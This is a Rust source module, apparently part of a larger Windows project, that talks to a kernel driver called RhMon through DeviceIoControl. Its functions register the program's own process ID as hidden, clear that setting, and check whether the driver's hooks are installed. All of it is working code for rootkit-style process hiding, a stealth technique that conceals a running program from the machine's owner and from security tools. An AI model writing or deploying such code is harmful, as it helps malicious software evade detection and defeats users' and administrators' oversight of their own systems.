//! Optional driver client.  Opens `\\.\RhMon` and sets/clears the hidden pid.
//!
//! IOCTLs MUST match `driver/rhmon/Driver.c`:
//! `CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800/0x801/0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)`
//! = `0x00222000 / 0x00222004 / 0x00222008`.

use windows::Win32::Foundation::{CloseHandle, HANDLE};
use windows::Win32::Storage::FileSystem::{
    CreateFileW, FILE_ATTRIBUTE_NORMAL, FILE_GENERIC_READ, FILE_GENERIC_WRITE, FILE_SHARE_READ, FILE_SHARE_WRITE, OPEN_EXISTING,
};
use windows::Win32::System::IO::DeviceIoControl;
use windows::core::HSTRING;

const SET_PID: u32 = 0x0022_2000;
const CLEAR: u32 = 0x0022_2004;
const STATUS: u32 = 0x0022_2008;

fn open() -> Option<HANDLE> {
    unsafe {
        CreateFileW(&HSTRING::from("\\\\.\\RhMon"), FILE_GENERIC_READ.0 | FILE_GENERIC_WRITE.0,
            FILE_SHARE_READ | FILE_SHARE_WRITE, None, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, None).ok()
    }
}

pub fn available() -> bool {
    match open() {
        Some(h) => { unsafe { let _ = CloseHandle(h); } true }
        None => false,
    }
}

pub fn hide_self() -> bool {
    let Some(h) = open() else { return false };
    let pid = std::process::id();
    let mut out = 0u32;
    let ok = unsafe {
        DeviceIoControl(h, SET_PID, Some(&pid as *const u32 as *const _), 4, None, 0, Some(&mut out), None).is_ok()
    };
    unsafe { let _ = CloseHandle(h); }
    ok
}

pub fn clear() {
    let Some(h) = open() else { return };
    let mut out = 0u32;
    unsafe {
        let _ = DeviceIoControl(h, CLEAR, None, 0, None, 0, Some(&mut out), None);
        let _ = CloseHandle(h);
    }
}

pub fn hooks_installed() -> bool {
    let Some(h) = open() else { return false };
    let mut buf = [0u32; 3];
    let mut out = 0u32;
    let ok = unsafe {
        DeviceIoControl(h, STATUS, None, 0, Some(buf.as_mut_ptr() as *mut _), 12, Some(&mut out), None).is_ok()
    };
    unsafe { let _ = CloseHandle(h); }
    ok && out >= 4 && buf[0] == 1
}
